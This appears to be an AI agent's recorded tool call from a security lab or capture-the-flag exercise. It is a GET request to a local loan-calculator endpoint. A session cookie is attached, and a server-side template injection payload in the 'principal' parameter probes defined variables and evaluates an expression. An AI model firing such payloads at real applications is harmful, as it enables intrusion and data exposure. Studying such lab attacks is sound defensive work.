# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; digits before 49 reveal additional defined vars; %(a)s format with request.args should output the args dict repr revealing all GET params the app sees","directly_call_identifier":"batch3_var_defined_and_args_dump","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"no","method":"GET","query-params":"principal={%if users is defined%}{%print(1)%}{%endif%}{%if loans is defined%}{%print(2)%}{%endif%}{%if database is defined%}{%print(3)%}{%endif%}{%if total is defined%}{%print(4)%}{%endif%}{%if amount is defined%}{%print(5)%}{%endif%}{%if calc is defined%}{%print(6)%}{%endif%}{%if output is defined%}{%print(7)%}{%endif%}{%if value is defined%}{%print(8)%}{%endif%}{%if token is defined%}{%print(9)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

